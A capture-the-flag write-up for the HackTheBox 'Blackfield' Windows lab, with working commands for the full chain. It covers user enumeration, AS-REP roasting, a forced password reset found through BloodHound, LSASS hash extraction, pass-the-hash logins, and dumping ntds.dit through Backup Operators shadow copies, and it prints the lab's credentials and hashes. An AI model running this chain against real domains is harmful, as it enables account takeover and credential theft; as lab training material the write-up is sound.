---
description: >-
  Blackfield HackTheBox Windows hard machine writeup covering Active Directory
  enumeration, AS-REP roasting, BloodHound password resets, LSASS credential
  extraction, and Backup Operators privilege escal
icon: microsoft
---

# Blackfield HackTheBox Writeup: Active Directory Backup Operators

## Blackfield

{% embed url="https://app.hackthebox.com/machines/Blackfield" %}

{% hint style="warning" %}
**Skills:**

* Active Directory enumeration
* AS-REP roasting
* BloodHound
* LSASS credential extraction
* Backup Operators privilege escalation
{% endhint %}

## Reconnaissance

Create a local workspace and confirm that the target is reachable.

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.229.17

mkdir {nmap,content,script,exploit}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2160).png" alt=""><figcaption></figcaption></figure>

Run a full TCP port scan.

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.129.229.17 -oG allPorts
```
{% endcode %}

The following ports are open:

> 53,88,135,389,445,593,3268,5985

<figure><img src="../../.gitbook/assets/image (2161).png" alt=""><figcaption></figcaption></figure>

Run service and version detection against the discovered ports.

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,389,445,593,3268,5985 10.129.229.17 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2162).png" alt=""><figcaption></figcaption></figure>

Add the domain and domain controller to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.229.17 BLACKFIELD.local DC01.BLACKFIELD.local' >> /etc/hosts 
```
{% endcode %}

Enumerate users with the `guest` account, then create a user list for brute-forcing.

{% code overflow="wrap" %}
```bash
nxc smb "10.129.229.17" -u guest -p '' --rid-brute

nxc smb "10.129.229.17" -u guest -p '' --rid-brute | grep 'SidTypeUser' | cut -d '\\' -f 2 | cut -d ' ' -f 1 > users.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2163).png" alt=""><figcaption></figcaption></figure>

Validate the discovered usernames with Kerbrute.

{% code overflow="wrap" %}
```bash
kerbrute userenum --dc 10.129.229.17 --domain "blackfield.local" users.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2164).png" alt=""><figcaption></figcaption></figure>

Check whether any valid accounts are vulnerable to AS-REP roasting.

{% code overflow="wrap" %}
```bash
GetNPUsers.py "blackfield.local/" -dc-ip "10.129.229.17" -usersfile users.txt -no-pass -format hashcat
```
{% endcode %}

The `support` account is vulnerable.

<figure><img src="../../.gitbook/assets/image (2165).png" alt=""><figcaption></figcaption></figure>

Crack the captured hash.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

The recovered credentials are:

* support
* \#00^BlackKnight

<figure><img src="../../.gitbook/assets/image (2166).png" alt=""><figcaption></figcaption></figure>

### Initial access

Use `smbmap` to confirm read access to the `profiles$` share, then connect to it.

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.229.17 -u 'support' -p '#00^BlackKnight'
smbclient -U 'support%#00^BlackKnight' //10.129.229.17/profiles$
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2167).png" alt=""><figcaption></figcaption></figure>

Download all available files.

{% code overflow="wrap" %}
```bash
recurse ON
prompt OFF
mget *
```
{% endcode %}

The downloaded profile directories do not contain useful files.

<figure><img src="../../.gitbook/assets/image (2168).png" alt=""><figcaption></figcaption></figure>

Collect Active Directory data with BloodHound.

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'support' -p '#00^BlackKnight' -d BLACKFIELD.local -dc DC01.BLACKFIELD.local -ns 10.129.229.17 -c All --zip
```
{% endcode %}

BloodHound shows that `support` can force a password change for `audit2020`.

<figure><img src="../../.gitbook/assets/image (2169).png" alt=""><figcaption></figcaption></figure>

Change the account password.

{% code overflow="wrap" %}
```bash
net rpc password "AUDIT2020" "newP@ssword2022" -U "blackfield.local"/"support"%"#00^BlackKnight" -S "10.129.229.17"
```
{% endcode %}

Verify that the password change succeeded.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.229.17 -u AUDIT2020 -p 'newP@ssword2022'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2170).png" alt=""><figcaption></figcaption></figure>

The `audit2020` account now has access to the `forensic` share.

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.229.17 -u 'audit2020' -p 'newP@ssword2022'
smbclient -U 'audit2020%newP@ssword2022' //10.129.229.17/forensic
```
{% endcode %}

The share contains three directories: `commands output`, `memory analysis`, and `tools`.

<figure><img src="../../.gitbook/assets/image (2171).png" alt=""><figcaption></figcaption></figure>

Download all files from the share.

{% code overflow="wrap" %}
```bash
recurse ON
prompt  OFF
mget *
```
{% endcode %}

The download contains an `lsass.zip` archive with an `lsass.DMP` file.

<figure><img src="../../.gitbook/assets/image (2172).png" alt=""><figcaption></figcaption></figure>

Extract the hashes from the memory dump.

{% code overflow="wrap" %}
```bash
pypykatz lsa minidump lsass.DMP
```
{% endcode %}

This retrieves the NT hashes of several users.

<figure><img src="../../.gitbook/assets/image (2173).png" alt=""><figcaption></figcaption></figure>

The `svc_backup` account is the relevant target.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.229.17 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d
```
{% endcode %}

The hash is valid.

<figure><img src="../../.gitbook/assets/image (2174).png" alt=""><figcaption></figcaption></figure>

Connect as `svc_backup` and retrieve the user flag.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.229.17 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2175).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

Check the current group memberships. The account belongs to the `Backup Operators` group.

{% code overflow="wrap" %}
```bash
whoami /all
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2176).png" alt=""><figcaption></figcaption></figure>

Download the required modules.

Download the required modules.

{% embed url="https://github.com/giuliano108/SeBackupPrivilege" %}

```bash
upload /workspace/exploit/SeBackupPrivilege/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegeCmdLets.dll
upload /workspace/exploit/SeBackupPrivilege/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegeUtils.dll
Import-Module ./SeBackupPrivilegeCmdLets.dll
Import-Module ./SeBackupPrivilegeUtils.dll
```

<figure><img src="../../.gitbook/assets/image (2177).png" alt=""><figcaption></figcaption></figure>

On the attacking machine, create a `raj.dsh` file.

{% code overflow="wrap" %}
```bash
set context persistent nowriters
add volume c: alias raj
create
expose %raj% z:
```
{% endcode %}

Convert the file to DOS format.

{% code overflow="wrap" %}
```bash
unix2dos raj.dsh
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2182).png" alt=""><figcaption></figcaption></figure>

Create a temporary directory on the target and upload the script.

{% code overflow="wrap" %}
```bash
cd c:\
mkdir temp
cd temp
upload /workspace/content/raj.dsh
diskshadow /s raj.dsh
robocopy /b z:\windows\ntds . ntds.dit
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2183).png" alt=""><figcaption></figcaption></figure>

Save the SYSTEM hive.

{% code overflow="wrap" %}
```bash
reg save hklm\system c:\Temp\system
```
{% endcode %}

Download the files to the attacking machine.

{% code overflow="wrap" %}
```bash
download ntds.dit
download system
```
{% endcode %}

Use `secretsdump` to extract the credentials.

{% code overflow="wrap" %}
```bash
secretsdump -ntds ntds.dit -system system local
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2184).png" alt=""><figcaption></figcaption></figure>

Connect as `Administrator` and retrieve the root flag.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.229.17 -u Administrator -H 184fb5e5178480be64824d4cd53b99ee
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2185).png" alt=""><figcaption></figcaption></figure>
